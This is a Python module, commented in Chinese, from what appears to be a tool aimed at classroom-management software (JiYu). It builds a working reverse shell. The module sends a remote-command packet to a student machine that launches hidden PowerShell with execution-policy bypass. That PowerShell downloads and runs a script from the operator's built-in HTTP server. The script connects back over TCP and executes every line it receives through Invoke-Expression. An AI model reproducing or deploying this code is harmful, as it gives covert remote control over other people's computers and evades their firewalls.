# SPDX-License-Identifier: MIT
"""反弹终端：本机监听端口，让目标主动连回来形成交互式命令行。

远程命令通道一条报文只装得下一百多个字符，完整的 PowerShell 反弹脚本塞不进
去，所以脚本由本机内置的小型 HTTP 服务提供，下发的命令只负责下载并执行它。
目标连回来的是它自己发起的出站连接，因此不受目标入站防火墙限制。
"""

import secrets
import socket
import threading
from collections import deque
from contextlib import suppress

from NeoJiYuTrainer.Packets import Codec as protocol
from NeoJiYuTrainer.Packets.Constants import COMMAND_MAX_BYTES
from NeoJiYuTrainer.Shared.HttpServer import HostedHttpServer
from NeoJiYuTrainer.Shared.Logs import Runtime as runtime
from NeoJiYuTrainer.System.Net.Local import detect_local_ip

# 命令通道按 UTF-16 单元计数，超出的部分会被拒绝，所以下发前先量一下长度。
MAX_COMMAND_CHARS = COMMAND_MAX_BYTES // 2
# 脚本路径取短名，把命令长度留给地址与端口。
SCRIPT_PATH = "/s.ps1"
# 目标回连通常几秒内完成，留够手工点按钮的余量。
ACCEPT_TIMEOUT = 0.5
READ_SIZE = 8192


def payload_script(host, port):
    """返回远端执行的 PowerShell 脚本。

    脚本按行拆分收到的数据再逐条执行，把每条命令的输出写回同一条连接，
    所以整段会话只需要目标发起一次出站连接。收发统一用 UTF-8：目标机的
    中文输出不会再被 ASCII 编码替换成问号，中文命令也能原样解析。

    脚本正文只使用 ASCII 字符：目标端用 ``WebClient.DownloadString`` 取脚本，
    它按系统的 ANSI 代码页解码，脚本文本里出现中文就会在目标上变成乱码。

    Args:
        host: 本机地址，也就是目标要连回来的地址。
        port: 本机监听的 TCP 端口。

    Returns:
        str: 脚本全文。
    """
    return (
        "$ErrorActionPreference='Continue'\n"
        "$c=New-Object Net.Sockets.TCPClient('%s',%d)\n"
        "$s=$c.GetStream()\n"
        "$e=New-Object System.Text.UTF8Encoding($false)\n"
        "$d=$e.GetDecoder()\n"
        "$b=New-Object byte[] %d\n"
        "$chars=New-Object char[] %d\n"
        "$buf=''\n"
        "$p=$e.GetBytes('PS> ')\n"
        "$s.Write($p,0,$p.Length)\n"
        "$s.Flush()\n"
        "while($true){\n"
        "  $i=$s.Read($b,0,%d)\n"
        "  if($i -le 0){break}\n"
        "  $n=$d.GetChars($b,0,$i,$chars,0)\n"
        "  if($n -gt 0){$buf=$buf+(-join $chars[0..($n-1)])}\n"
        "  while($buf.IndexOf([char]10) -ge 0){\n"
        "    $n=$buf.IndexOf([char]10)\n"
        "    $line=$buf.Substring(0,$n).TrimEnd([char]13)\n"
        "    $buf=$buf.Substring($n+1)\n"
        "    if($line.Trim().Length -eq 0){continue}\n"
        "    try{$out=Invoke-Expression $line 2>&1}\n"
        "    catch{$out=@('[!] '+$_.Exception.Message)}\n"
        "    $r=($out | ForEach-Object {\n"
        "      if($_ -is [System.Management.Automation.ErrorRecord]){\n"
        "        '[!] '+$_.Exception.Message\n"
        "      }else{$_}\n"
        "    } | Out-String -Width 4096)+'PS> '\n"
        "    $x=$e.GetBytes($r)\n"
        "    $s.Write($x,0,$x.Length)\n"
        "    $s.Flush()\n"
        "  }\n"
        "}\n"
        "$c.Close()\n" % (host, port, READ_SIZE, READ_SIZE, READ_SIZE)
    )


def connect_command(host, http_port, path=SCRIPT_PATH):
    """返回下发给目标的命令：下载脚本并立即执行。

    Args:
        host: 本机地址。
        http_port: 提供脚本的 HTTP 端口。
        path: 脚本路径。

    Returns:
        str: 可以直接走远程命令通道的一条命令。
    """
    return (
        'powershell -w hidden -ep Bypass -c "$c=[Net.WebClient]::new();'
        "$c.Proxy=$null;iex($c.DownloadString('http://%s:%d%s'))\""
        % (host, http_port, path)
    )


class ShellServer:
    """监听目标回连的 TCP 端口，并提供脚本下载服务。

    Attributes:
        bind_ip: 监听地址，默认限制在全部网卡。
        local_ip: 目标用来回连的本机地址，留空时按目标地址自动探测。
    """

    def __init__(self, bind_ip="0.0.0.0", port=0, local_ip=None, target=None):
        self.bind_ip = bind_ip
        self.local_ip = local_ip or ""
        self.target = target or ""
        self._socket = None
        self._http = None
        self._client = None
        self._thread = None
        self._reader = None
        self._lock = threading.Lock()
        self._output = deque(maxlen=4096)
        self._address = ""
        self._port = int(port)
        self._http_port = 0
        self._closed = False
        # 每次监听用随机路径，避免局域网内任意主机猜到 /s.ps1 后抢在目标
        # 之前取走脚本或用它抢占 TCP 会话。
        self._script_path = "/s/%s.ps1" % secrets.token_urlsafe(8)
        self._native_shell = None
        self._native_prev_connected = False
        self._native_prev_address = ""
        # 原生只负责搬运字节，编码与跨块切分由与 Python 回退相同的解码器处理。
        self._native_decoder = _StreamDecoder()
        try:
            from NeoJiYuTrainer.System.Net import Native as native

            self._native_shell = native.shell_server_start(bind_ip, port)
        except (OSError, AttributeError) as error:
            runtime.debug(
                "反弹终端", "原生终端服务不可用，回退 Python 实现", str(error)
            )
            self._native_shell = None
        else:
            if self._native_shell is None:
                runtime.debug("反弹终端", "原生终端服务返回空句柄，回退 Python 实现")
        if self._native_shell is not None:
            self._port = self._native_shell.port

    @property
    def port(self):
        """返回实际监听的 TCP 端口，未启动时为配置值。"""
        return self._port

    @property
    def http_port(self):
        """返回脚本服务的 HTTP 端口，未启动时为 0。"""
        return self._http_port

    @property
    def connected(self):
        """返回目标是否已连上。"""
        if self._native_shell is not None:
            return self._native_shell.connected()
        with self._lock:
            return self._client is not None

    @property
    def address(self):
        """返回已连接目标的地址，未连接时为空串。"""
        if self._native_shell is not None:
            return self._native_shell.address()
        with self._lock:
            return self._address

    def start(self):
        """开始监听，并启动脚本服务。

        Returns:
            ShellServer: 自身，便于链式调用。

        Raises:
            OSError: 端口被占用或无权限绑定。
        """
        if self._native_shell is not None:
            self._closed = False
            try:
                self._start_http()
            except OSError:
                self._closed = True
                with suppress(Exception):
                    self._native_shell.close()
                self._native_shell = None
                self._http_port = 0
                raise
            runtime.info(
                "反弹终端",
                "开始监听",
                "绑定：%s；TCP 端口：%d；脚本端口：%d；目标：%s"
                % (self.bind_ip, self._port, self._http_port, self.target or "未指定"),
            )
            self._push("正在 %s:%d 等待目标连回…" % (self.bind_ip, self._port))
            return self
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        if hasattr(socket, "SO_EXCLUSIVEADDRUSE"):
            # 与原生 create_tcp_listener 一致：Windows 上独占绑定，
            # 避免回退端口被其他进程复用抢占。
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_EXCLUSIVEADDRUSE, 1)
        else:
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        try:
            sock.bind((self.bind_ip, self._port))
            # 目标可能重复下发连接命令，多留几个排队位，避免第二次连回被丢掉。
            sock.listen(5)
        except OSError:
            sock.close()
            raise
        sock.settimeout(ACCEPT_TIMEOUT)
        self._socket = sock
        self._port = sock.getsockname()[1]
        self._closed = False
        try:
            self._start_http()
        except OSError:
            self._closed = True
            if self._http is not None:
                with suppress(Exception):
                    self._http.close()
                self._http = None
            self._http_port = 0
            with suppress(OSError):
                sock.close()
            self._socket = None
            raise
        self._thread = threading.Thread(target=self._accept_loop, daemon=True)
        self._thread.start()
        runtime.info(
            "反弹终端",
            "开始监听",
            "绑定：%s；TCP 端口：%d；脚本端口：%d；目标：%s"
            % (self.bind_ip, self._port, self._http_port, self.target or "未指定"),
        )
        self._push("正在 %s:%d 等待目标连回…" % (self.bind_ip, self._port))
        return self

    def script(self):
        """返回当前要发的脚本，地址与端口按实际监听值生成。"""
        return payload_script(self.callback_host(), self._port)

    def callback_host(self, target=None):
        """返回目标回连用的本机地址。

        Args:
            target: 目标地址；省略时用构造时记录的目标，用于挑对出口网卡。

        Returns:
            str: 目标应该连接的本机 IPv4 地址。
        """
        if self.local_ip:
            return self.local_ip
        return detect_local_ip(target or self.target or None)

    def command(self):
        """返回下发给目标的连接命令。

        Returns:
            str: 一条可以直接通过远程命令通道发送的命令。

        Raises:
            ValueError: 服务尚未启动，或命令超出报文容量。
        """
        if not self._http_port:
            raise ValueError("请先开始监听，再生成连接命令")
        # 目标地址可能在“开始监听”之后才改；原生脚本服务保存的是启动时的
        # 正文，生成命令前用最新 target 刷新一次，避免目标连回旧网卡地址。
        if self._http is not None and hasattr(self._http, "set_body"):
            self._http.set_body(self.script())
        text = connect_command(self.callback_host(), self._http_port, self._script_path)
        if len(text) > MAX_COMMAND_CHARS:
            raise ValueError(
                "连接命令超过远程命令通道容量（%d 个字符）" % MAX_COMMAND_CHARS
            )
        return text

    def poll(self):
        """取出并清空这段时间新增的输出。"""
        if self._native_shell is not None:
            raw = self._native_shell.poll()
            connected = self._native_shell.connected()
            address = self._native_shell.address() if connected else ""
            new_session = connected and (
                not self._native_prev_connected or address != self._native_prev_address
            )
            if new_session:
                # 新连接从干净的字符边界开始，丢掉上一条会话残留的半个字符。
                self._native_decoder = _StreamDecoder()
            data = self._native_decoder.feed(raw) if raw else ""
            prefix = ""
            if new_session:
                prefix = "\n目标已连回：%s\n" % address
            elif not connected and self._native_prev_connected:
                prefix = "\n连接已断开\n"
            self._native_prev_connected = connected
            self._native_prev_address = address
            with self._lock:
                pending = "".join(self._output)
                self._output.clear()
            if new_session:
                return pending + prefix + data
            # 断开提示放在最后一批输出之后，与回退路径的入队顺序一致。
            return pending + data + prefix
        with self._lock:
            data = "".join(self._output)
            self._output.clear()
        return data

    def send(self, text):
        """把一条命令发给目标。

        Args:
            text: 命令文本；未以换行结尾时自动补一个。

        Returns:
            bool: 目标已连接并写出成功返回 True。
        """
        payload = text if text.endswith("\n") else text + "\r\n"
        if self._native_shell is not None:
            if not self._native_shell.send(payload):
                runtime.warning(
                    "反弹终端", "发送命令失败", "原生终端连接不可用或发送失败"
                )
                self._push("\n发送失败：目标连接已断开\n")
                return False
            return True
        with self._lock:
            client = self._client
        if client is None:
            return False
        try:
            client.sendall(payload.encode("utf-8"))
        except OSError as error:
            runtime.warning("反弹终端", "发送命令失败", str(error))
            self._push("\n发送失败：%s\n" % error)
            return False
        return True

    def close(self):
        """断开目标并停止监听。"""
        if self._closed:
            return
        self._closed = True
        if self._native_shell is not None:
            native = self._native_shell
            self._native_shell = None
            native.close()
        with self._lock:
            client = self._client
            self._client = None
            self._address = ""
        if client is not None:
            _shutdown(client)
        if self._socket is not None:
            with suppress(OSError):
                self._socket.close()
            self._socket = None
        if self._http is not None:
            self._http.close()
            self._http = None
        self._http_port = 0
        self._push("\n监听已停止\n")

    def _serve_script(self, request):
        """把当前反弹脚本发给目标，只接受本次监听的随机路径。"""
        if request.path.split("?", 1)[0] != self._script_path:
            request.send_error(404)
            return
        body = self.script().encode("utf-8")
        request.send_response(200)
        request.send_header("Content-Type", "text/plain; charset=utf-8")
        request.send_header("Content-Length", str(len(body)))
        request.end_headers()
        request.wfile.write(body)

    def _start_http(self):
        """启动只提供脚本的小型 HTTP 服务，优先用原生实现。"""
        from NeoJiYuTrainer.System.Net import Native as native

        native_server = native.script_server_start(
            self.bind_ip, self.script(), self._script_path
        )
        if native_server is not None:
            self._http = native_server
            self._http_port = native_server.port
            runtime.debug(
                "反弹终端", "脚本 HTTP 服务已启动（原生）", "端口：%d" % self._http_port
            )
            return
        runtime.debug("反弹终端", "原生脚本 HTTP 服务不可用，回退 Python 实现")
        http = HostedHttpServer(bind_host=self.bind_ip, handler=self._serve_script)
        self._http = http
        self._http_port = http.port
        http.start()

    def _accept_loop(self):
        """持续等待目标连回，新会话顶替旧会话。"""
        # 先把监听套接字留住，关闭时它会被置空，循环里再取会拿到 None。
        listener = self._socket
        while not self._closed:
            try:
                client, address = listener.accept()
            except socket.timeout:
                continue
            except OSError as error:
                if not self._closed:
                    runtime.warning("反弹终端", "监听连接失败", str(error))
                else:
                    runtime.debug("反弹终端", "监听套接字已关闭", str(error))
                return
            with self._lock:
                previous = self._client
                self._client = client
                self._address = "%s:%d" % (address[0], address[1])
            # 目标重发连接命令时会建新连接，旧连接可能已经半死，直接让位。
            if previous is not None and previous is not client:
                _shutdown(previous)
            client.settimeout(None)
            runtime.info("反弹终端", "目标已连回", "地址：%s" % self._address)
            self._push("\n目标已连回：%s\n" % self._address)
            self._reader = threading.Thread(
                target=self._read_loop, args=(client,), daemon=True
            )
            self._reader.start()

    def _read_loop(self, client):
        """持续读取目标输出，直到连接断开。"""
        decoder = _StreamDecoder()
        while not self._closed:
            try:
                data = client.recv(READ_SIZE)
            except OSError as error:
                runtime.debug("反弹终端", "读取目标输出中断", str(error))
                break
            if not data:
                break
            text = decoder.feed(data)
            if text:
                self._push(text)
        _shutdown(client)
        # 旧会话断开时新会话可能已经接管，只有当前会话才有资格报断开。
        with self._lock:
            if self._client is not client:
                return
            self._client = None
            self._address = ""
        runtime.info("反弹终端", "目标连接已断开")
        self._push("\n连接已断开\n")

    def _push(self, text):
        with self._lock:
            self._output.append(text)


def _shutdown(sock):
    """优雅关闭一条连接：先发 FIN 再关句柄，目标端能正常收尾退出。"""
    with suppress(OSError):
        sock.shutdown(socket.SHUT_RDWR)
    with suppress(OSError):
        sock.close()


class _StreamDecoder:
    """跨数据块解码目标输出：控制台默认 GBK，也兼容 UTF-8。

    多字节字符可能被 TCP 分块切断，块尾那几个字节要留到下一块再解，
    否则半个汉字会被当成乱码替换掉。
    """

    def __init__(self):
        self._pending = b""

    def feed(self, data):
        """解码一个新数据块。

        Args:
            data: 刚收到的字节。

        Returns:
            str: 解出的文本；没有完整字符可解时返回空串。
        """
        buffer = self._pending + data
        for encoding in ("utf-8", "gbk"):
            try:
                text = buffer.decode(encoding)
            except UnicodeDecodeError as error:
                # 只有“块尾截断多字节字符”才留到下一块；中间的非法字节
                # 说明该换下一种编码，不能把整块文本都判成 GBK。
                if error.reason in (
                    "unexpected end of data",
                    "incomplete multibyte sequence",
                ):
                    self._pending = buffer[error.start :]
                    prefix = buffer[: error.start]
                    return prefix.decode(encoding, errors="ignore") if prefix else ""
                continue
            self._pending = b""
            return text
        self._pending = b""
        return buffer.decode("gbk", errors="replace")


def send_command(host, command, port=4705, report=None):
    """把一条远程命令单播给目标。

    Args:
        host: 目标地址。
        command: 命令文本，超出报文容量会抛异常。
        port: 学生端 UDP 端口。
        report: 进度回调。

    Returns:
        int: 发送的字节数。
    """
    packet = bytes(protocol.pkg_sendlist("-c", command))
    runtime.debug(
        "反弹终端",
        "下发连接命令",
        "目标：%s；端口：%d；报文：%d 字节" % (host, port, len(packet)),
    )
    from NeoJiYuTrainer.System.Net import Native as native

    sent_count = native.send([packet], [host], port)
    if sent_count <= 0:
        raise OSError("连接命令未能发出，目标地址不可达")
    sent = len(packet)
    if report:
        report("远程命令 → %s（%d 字节）" % (host, sent))
    return sent
